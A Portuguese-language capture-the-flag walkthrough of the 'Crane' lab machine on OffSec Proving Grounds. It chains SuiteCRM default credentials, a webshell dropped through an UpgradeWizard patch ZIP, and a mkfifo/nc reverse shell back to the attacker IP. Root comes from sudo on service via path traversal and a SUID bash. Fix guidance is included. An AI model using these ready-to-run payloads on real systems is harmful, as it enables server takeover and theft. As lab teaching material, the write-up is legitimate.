---
tags: [pentest, ctf, writeup, offsec, suitecrm]
alvo: "192.168.139.146"
hostname: "crane"
plataforma: "OffSec Proving Grounds Practice"
servico: "SuiteCRM 7.12.3"
cve: ""
nivel: "Medium"
status: "rooted"
data: "2026-09-24"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Crane (192.168.139.146)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `manifest.php`, `s.php` (webshell), `pkg_patch.zip` (pacote de exploração).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web](#fase-2--enumeração-web)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 22/SSH · 80/HTTP · 3306/MySQL
  → Enum web (SuiteCRM 7.12.3 CE) → credenciais padrão admin:admin
    → UpgradeWizard package upload (type=patch) → webshell /files/s.php
      → www-data shell → sudo NOPASSWD /usr/sbin/service
        → service path traversal GTFOBins → SUID bash → root
```

**Resumo executivo:** A máquina expõe um SuiteCRM com credenciais padrão. O mecanismo de upload de patches do UpgradeWizard copia todos os ficheiros do ZIP para o webroot sem filtrar extensões PHP, permitindo depositar um webshell. A escalação explora uma regra `sudo NOPASSWD` em `/usr/sbin/service` com path traversal documentado no GTFOBins para criar um bash SUID e ler o `proof.txt` como root.

---

## Como pensar neste alvo

- **Observação inicial:** Porto 80 serve directamente o painel de login do SuiteCRM; versão 7.12.3 CE confirmada via endpoint público `/sugar_version.json`. MySQL exposto na 3306 indica potencial SQLi lateral.
- **Restrição:** CVEs de RCE de SuiteCRM mais antigos (logger extension bypass CVE-2020-28328, CVE-2021-42840) estão patchados em 7.12.3. O `secure_file_priv` no MySQL está restrito a `/var/lib/mysql-files/`, impedindo `INTO OUTFILE` para o webroot.
- **Pergunta ofensiva:** "O UpgradeWizard, que requer apenas autenticação de admin, filtra extensões PHP nos ficheiros que extrai do ZIP?"
- **Hipótese:** O mecanismo de cópia de ficheiros não distingue `.php` de outros ficheiros — qualquer ficheiro no ZIP aterra no webroot.
- **Teste → resultado:** Upload de um ZIP com `manifest.php` (type=patch, sem chamadas a funções) e `files/s.php` — o servidor reportou "Files Copied Successfully" com o caminho `/var/www/html/files/s.php`; `curl .../files/s.php?c=id` retornou `uid=33(www-data)`.

---

## Conceitos para iniciante total

### UpgradeWizard Package Upload (Authenticated RCE)

- **O que é:** O SuiteCRM/SugarCRM inclui um assistente de actualização que aceita ficheiros ZIP com patches. O ZIP deve conter um `manifest.php` com metadados do pacote e pode conter ficheiros adicionais declarados em `$installdefs['copy']`.
- **Por que o bug existe:** O mecanismo de instalação extrai **todos** os ficheiros do ZIP para o webroot (`/var/www/html/`) preservando a estrutura de pastas — independentemente de `$installdefs`. Um ficheiro `.php` incluído no ZIP fica imediatamente acessível e executável pelo Apache.
- **Efeito prático:** Um administrador autenticado pode colocar qualquer ficheiro (incluindo PHP) em qualquer sub-caminho do webroot e obter execução remota de código.
- **Analogia:** É como um sistema de actualizações de loja que descompacta a caixa enviada directamente na montra — se a caixa contiver uma porta traseira, ela fica instalada na loja.

### sudo service — GTFOBins path traversal

- **O que é:** O comando `service <nome>` executa o script `/etc/init.d/<nome>`. Ao usar `../../bin/sh` como "nome do serviço", o sistema resolve o caminho para `/etc/init.d/../../bin/sh` = `/bin/sh`.
- **Por que o bug existe:** A configuração `sudo` permite que `www-data` execute `/usr/sbin/service` com qualquer argumento sem password. O binário `service` não sanitiza o argumento "nome do serviço", aceitando path traversal.
- **Efeito prático:** Qualquer binário do sistema pode ser executado como root — `cp`, `chmod`, `bash`, etc.
- **Analogia:** Pedir ao gestor para "activar o serviço número `../../cofre`" — o sistema de endereçamento não valida o caminho e entrega acesso ao cofre em vez do serviço solicitado.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.139.146` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | `crane` (sem necessidade de entrada em `/etc/hosts`) |
| Ferramentas usadas | `nmap`, `whatweb`, `curl`, `python3`, `nc`, `zip` |
| Wordlists | Não utilizadas nesta máquina |

> ⚠️ Variáveis (`IP_ALVO`, `IP_TUN0`) só aparecem aqui e nos pré-requisitos. No corpo, os valores reais são usados directamente.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objectivo:** Descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.139.146
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65 535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
3306/tcp  open  mysql
33060/tcp open  mysqlx
```

**O que observar:** Porto 80 HTTP é o principal vector. MySQL exposto na 3306 é ponto de atenção para SQLi. Sem serviço FTP/SMB — ataque concentrado no web.

**Decisão tomada:** Scan detalhado nas 4 portas abertas.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p 22,80,3306,33060 -sC -sV -oN /tmp/nmap_crane.txt 192.168.139.146
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p 22,80,3306,33060` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exacta → CVE certo |
| `-oN arquivo` | Salva saída normal | Registo para o writeup |

**Saída obtida:**

```
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp    open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: SuiteCRM
3306/tcp  open  mysql   MySQL 8.0.31
33060/tcp open  mysqlx?

Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- `http-title: SuiteCRM` — CMS identificado directamente pelo título.
- Apache 2.4.38 + PHP 7.3 (Debian Buster).
- MySQL 8.0.31 — versão moderna, sem vulnerabilidades de autenticação triviais.

**Decisão tomada:** Enumerar o SuiteCRM na porta 80.

---

## Fase 2 — Enumeração Web

**Hipótese/Objectivo:** Confirmar a versão exacta do SuiteCRM e verificar credenciais padrão antes de qualquer exploit.

```bash
curl -sI http://192.168.139.146 | grep -iE "server|x-powered|set-cookie"
whatweb http://192.168.139.146
```

**Saída obtida:**

```
Server: Apache/2.4.38 (Debian)
Set-Cookie: PHPSESSID=88cib...; path=/

http://192.168.139.146 [200 OK] Apache[2.4.38], PHP[7.3],
  Title[SuiteCRM], X-UA-Compatible[IE=edge]
```

**Confirmar versão exacta via endpoint público:**

```bash
curl -s http://192.168.139.146/sugar_version.json
```

```
{"sugar_version":"7.12.3","sugar_flavor":"CE","sugar_build":"1001"}
```

**Confirmar credenciais padrão via API REST:**

```bash
# MD5 de "admin" = 21232f297a57a5a743894a0e4a801fc3
curl -s -X POST http://192.168.139.146/service/v4/rest.php \
  -d 'method=login&input_type=JSON&response_type=JSON' \
  --data-urlencode 'rest_data={"user_auth":{"user_name":"admin","password":"21232f297a57a5a743894a0e4a801fc3"}}'
```

```
{"id":"a7b3...","module_name":"Users","name":"Administrator"}
```

**Decisão tomada:** Credenciais `admin:admin` confirmadas. Procurar vector de RCE autenticado para SuiteCRM 7.12.3.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objectivo:** SuiteCRM 7.12.3 com admin autenticado — existe vector de execução de código?

```bash
searchsploit "suitecrm"
```

**Saída obtida:**

```
SuiteCRM 7.10.7 - 'parentTab' SQL Injection      | php/webapps/46310.txt
SuiteCRM 7.11.15 - 'last_name' Remote Code Exec  | php/webapps/49001.py
SuiteCRM 7.11.18 - Remote Code Execution (RCE)   | php/webapps/50531.rb
```

Os CVEs de RCE (logger extension bypass) estão patchados em 7.12.3. O EDB-40027 (SugarCRM ≤ 6.5.18) documenta que o **UpgradeWizard** executa o `manifest.php` de qualquer pacote enviado — mas em 7.12.3 chamadas directas a funções no manifest são bloqueadas por análise estática.

**Insight crítico descoberto durante testes:**
O servidor copia **todos** os ficheiros do ZIP para `/var/www/html/` preservando a estrutura de pastas, independentemente da intenção declarada em `$installdefs`. Um webshell PHP no ZIP aterra directamente no webroot.

**Restrições adicionais confirmadas:**
- `type=langpack` e `type=module` são rejeitados: *"You can only upload patches on this page"*.
- `type=patch` é aceite → pacote listado como "ready to be installed".
- Funções PHP no `manifest.php` (`exec`, `system`, `file_put_contents`, variáveis-função) são bloqueadas por análise estática.

### Confirmar que o vetor existe no alvo

```bash
# Verificar que o UpgradeWizard está acessível
curl -so /dev/null -w "%{http_code}" \
  -b cookies.txt \
  "http://192.168.139.146/index.php?module=UpgradeWizard&action=index"
```

```
200
```

### Execução do exploit

**Preparar o pacote malicioso** (ver [`Artefatos/`](Artefatos/)):

```bash
mkdir -p /tmp/pkg/files

# Webshell PHP (Artefatos/s.php)
echo '<?php @system($_GET["c"]); ?>' > /tmp/pkg/files/s.php

# manifest.php sem chamadas a funções (Artefatos/manifest.php)
cat > /tmp/pkg/manifest.php << 'MANIFEST'
<?php
$manifest = array(
  'acceptable_sugar_versions' => '',
  'acceptable_sugar_flavors'  => array('CE'),
  'key'             => 'mypatch',
  'name'            => 'shell_patch',
  'type'            => 'patch',
  'version'         => '1.0',
  'published_date'  => '2024-01-01',
  'is_uninstallable'=> false,
);
MANIFEST

echo '<?php $mod_strings = array();' > /tmp/pkg/language.php

# Montar o ZIP (Artefatos/pkg_patch.zip)
cd /tmp && zip -j pkg_patch.zip pkg/manifest.php pkg/language.php
cd /tmp/pkg && zip /tmp/pkg_patch.zip files/s.php
```

**Autenticar e fazer upload (step 2):**

```bash
# Autenticar — guardar cookies em ficheiro
curl -sc /tmp/cookies.txt \
  "http://192.168.139.146/index.php?module=Users&action=Login" -o /dev/null

curl -sb /tmp/cookies.txt -c /tmp/cookies.txt -X POST \
  http://192.168.139.146/index.php \
  -d 'module=Users&action=Authenticate&return_module=Users&return_action=Login' \
  -d 'user_name=admin&username_password=admin&Login=Log+In' -o /dev/null

# Upload — step=2 com run=upload (form the_form, enctype multipart)
curl -s -b /tmp/cookies.txt \
  -F "module=UpgradeWizard" \
  -F "action=index" \
  -F "step=2" \
  -F "run=upload" \
  -F "upgrade_zip_escaped=pkg_patch.zip" \
  -F "upgrade_zip=@/tmp/pkg_patch.zip;type=application/zip" \
  http://192.168.139.146/index.php | grep -o "shell_patch.*Patch"
```

```
shell_patch</td><td>Patch
```

**Instalar o pacote (step 4):**

O pacote aparece na lista "ready to be installed". O passo de instalação copia todos os ficheiros para o webroot.

```bash
curl -s -b /tmp/cookies.txt -X POST http://192.168.139.146/index.php \
  -d 'module=UpgradeWizard&action=index&step=4' \
  | grep -o "Files Copied Successfully"
```

```
Files Copied Successfully
```

Ficheiros copiados para:
- `/var/www/html/files/s.php` ← webshell
- `/var/www/html/manifest.php`
- `/var/www/html/language.php`

**Verificar execução de código:**

```bash
curl -s "http://192.168.139.146/files/s.php?c=id;hostname"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
crane
```

**Listener (se reverse shell preferida):**

```bash
nc -lnvp 4445
```

| Flag | O que faz |
|---|---|
| `-l` | Modo listen |
| `-n` | Sem resolução DNS |
| `-v` | Verboso |
| `-p 4445` | Porta local de escuta |

**Payload no alvo** (executado via webshell):

```
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.45.167 4445 >/tmp/f
```

**Decisão tomada:** Shell obtido como `www-data` → enumerar escalação de privilégios.

---

## Fase 4 — Pós-exploração

**Macro de conveniência para o webshell:**

```bash
WS() { curl -sG "http://192.168.139.146/files/s.php" --data-urlencode "c=$1"; }
```

**Reconhecimento imediato:**

```bash
WS "id && whoami && hostname"
WS "find /var/www -name 'local.txt' 2>/dev/null"
WS "cat /etc/passwd | grep -v nologin | grep -v false"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
crane

/var/www/local.txt

root:x:0:0:root:/root:/bin/bash
sync:x:4:65534:sync:/bin:/bin/sync
```

**Flag de utilizador:**

```bash
WS "cat /var/www/local.txt"
```

```
ab6de16f8fb279be438f1f4e854f2f6c
```

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`.

**Checklist executada:**

```bash
WS "sudo -l 2>&1"
WS "find / -perm -4000 -type f 2>/dev/null"
WS "getcap -r / 2>/dev/null"
WS "cat /etc/crontab"
```

**Saída obtida (sudo -l):**

```
User www-data may run the following commands on localhost:
    (ALL) NOPASSWD: /usr/sbin/service
```

| Comando | O que procura |
|---|---|
| `sudo -l` | Comandos sudo sem senha |
| `find / -perm -4000` | Binários SUID (rodam como dono) |
| `getcap -r /` | Capabilities perigosas |
| `/etc/crontab` | Tarefas agendadas como root |

**Vetor de privesc identificado:** `sudo NOPASSWD` em `/usr/sbin/service`.

**GTFOBins:** https://gtfobins.github.io/gtfobins/service/#sudo

O `service <nome>` executa `/etc/init.d/<nome>`. O argumento `../../bin/sh` resolve para `/bin/sh` — sem validação do nome.

**Confirmar execução root:**

```bash
WS "sudo service ../../bin/sh -c 'id > /tmp/t.txt'"
WS "cat /tmp/t.txt"
```

```
uid=0(root) gid=0(root) groups=0(root)
```

**Criar SUID bash:**

O `sudo service ../../bin/sh -c 'cmd > file'` não propaga redirecionamentos em todos os contextos através do `service`. A abordagem fiável é usar `cp` e `chmod` como comandos independentes:

```bash
# Copiar bash para /tmp como root
WS "sudo service ../../bin/cp /bin/bash /tmp/bb"

# Definir SUID bit
WS "sudo service ../../bin/chmod 4755 /tmp/bb"

# Confirmar SUID activo
WS "ls -la /tmp/bb"
```

```
-rwsr-xr-x 1 root root 1168776 Sep 24 13:41 /tmp/bb
```

**Ler proof.txt:**

```bash
# -p preserva euid=root; -c executa o comando
WS "/tmp/bb -p -c 'id; cat /root/proof.txt'"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
c7da1612decf0a348afcb57b6f6726eb
```

---

## Alternativa visual com Burp Suite

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Navegar para `http://192.168.139.146/index.php?module=UpgradeWizard&action=index`
3. No passo de upload, seleccionar `pkg_patch.zip`
4. Interceptar o POST com `step=2` e `run=upload` — confirmar que `upgrade_zip` está incluído
5. Avançar até ao passo de instalação (`step=4`) → observar "Files Copied Successfully" na resposta

**🤖 Como foi feito (equivalente headless):**

```bash
curl -s -b /tmp/cookies.txt \
  -F "module=UpgradeWizard" -F "action=index" -F "step=2" -F "run=upload" \
  -F "upgrade_zip_escaped=pkg_patch.zip" \
  -F "upgrade_zip=@/tmp/pkg_patch.zip;type=application/zip" \
  http://192.168.139.146/index.php
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Logger extension `.php` bloqueada — "Invalid logger_file_ext" | CVE-2020-28328 / CVE-2021-42840 patchados em 7.12.3; allowlist não inclui `.php` | Abandono do vector logger; pivotagem para UpgradeWizard |
| Upload com `type=langpack` ou `type=module` rejeitado | A página só aceita pacotes do tipo `patch` | Alterar `type` para `'patch'` no `manifest.php` |
| Funções PHP no manifest bloqueadas: "Invalid usage of a function" | Análise estática de tokens bloqueia qualquer chamada a função antes da inclusão | Não usar funções no manifest; deixar o mecanismo de cópia depositar o webshell |
| `sudo service ../../bin/sh -c 'cat /root/proof.txt'` retorna listagem do sistema de ficheiros | Redirecionamentos e pipes não propagam correctamente através do `service` | Usar `cp` + `chmod` separados para criar SUID bash; ler com `/tmp/bb -p -c '...'` |
| `sudo service ../../bin/bash -c 'cmd'` mostra `ls /root` como se fosse `/` | O bash invocado via `service` tem CWD diferente; `/root/` foi interpretado como path relativo | Confirmado via `stat /root` — directório é `drwx------`. Solução: SUID bash com `-p` |
| MySQL `INTO OUTFILE` para webroot bloqueado | `secure_file_priv='/var/lib/mysql-files/'` restringe escritas a esse directório | Não usar vector MySQL para RCE nesta máquina |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Credenciais padrão `admin:admin` | Sem política de alteração obrigatória de password na instalação | Exigir password forte no primeiro login; activar MFA |
| UpgradeWizard copia todos os ficheiros do ZIP para o webroot | O mecanismo de instalação de patches não filtra extensões executáveis (`.php`, `.phtml`, etc.) | Actualizar para SuiteCRM ≥ 7.12.6; filtrar extensões PHP em pacotes; mover `upload/` para fora do DocumentRoot |
| `sudo NOPASSWD /usr/sbin/service` para `www-data` | Regra `sudoers` excessivamente permissiva; `service` não valida o nome do serviço | Remover a regra; se necessário, usar `systemctl restart suitecrm.service` com nome exacto e sem wildcard |

---

## Glossário

- **RCE** — Remote Code Execution; execução de código arbitrário no servidor alvo a partir de uma ligação remota.
- **Webshell** — ficheiro PHP (ou noutra linguagem) depositado no servidor que aceita comandos via parâmetro HTTP e os executa no sistema operativo.
- **UpgradeWizard** — componente do SuiteCRM/SugarCRM para instalar patches e módulos via ficheiro ZIP. Requer autenticação como administrador.
- **manifest.php** — ficheiro obrigatório no ZIP de um pacote SuiteCRM. Descreve metadados (nome, tipo, versão) e instruções de instalação (`$installdefs`).
- **SUID** — Set-UID; bit especial de permissão que faz um executável correr com as permissões do seu dono (frequentemente root), independentemente de quem o invoca.
- **euid** — Effective User ID; o ID que o kernel usa para verificar permissões. Um processo com `euid=0` tem privilégios de root mesmo que `uid` seja outro.
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições de shell ou elevar privilégios — https://gtfobins.github.io.
- **Path traversal** — técnica que usa sequências como `../../` para navegar fora do directório previsto e aceder a recursos noutros caminhos.
- **sudo NOPASSWD** — configuração em `/etc/sudoers` que permite a um utilizador executar um comando como root sem introduzir password.
- **secure_file_priv** — variável de configuração do MySQL que restringe os directórios onde `LOAD FILE` e `INTO OUTFILE` podem operar.
- **CVE-2023-5350** — SQLi booleana no endpoint `export` do SuiteCRM (< 7.12.6); usado neste alvo para enumeração (não necessário para o foothold).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + `whatweb` antes de qualquer feroxbuster
- [x] Versão do CMS confirmada via `/sugar_version.json` antes de searchsploit
- [x] Credenciais padrão testadas via API REST antes de brute-force
- [x] Tipo de pacote correcto (`patch`) identificado por erro de rejeição
- [x] Webshell confirmado com `curl .../files/s.php?c=id` antes de reverse shell
- [x] `sudo -l` como primeiro check pós-shell
- [x] GTFOBins consultado para `service` antes de tentar outras técnicas
- [x] Flags localizadas por `find`; conteúdo lido e verificado
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap -p- → nmap -sC -sV
  → curl -sI + whatweb → SuiteCRM 7.12.3 CE (Apache 2.4.38 / PHP 7.3)
    → /sugar_version.json → versão confirmada
      → API REST v4 (MD5 admin) → admin:admin confirmado
        → UpgradeWizard step=2 (type=patch) → ZIP com files/s.php copiado para webroot
          → curl /files/s.php?c=id → www-data RCE
            → /var/www/local.txt → ab6de16f8fb279be438f1f4e854f2f6c
            → sudo -l → NOPASSWD /usr/sbin/service
              → service ../../bin/cp /bin/bash /tmp/bb
              → service ../../bin/chmod 4755 /tmp/bb
                → /tmp/bb -p -c 'cat /root/proof.txt'
                  → c7da1612decf0a348afcb57b6f6726eb ✓
```
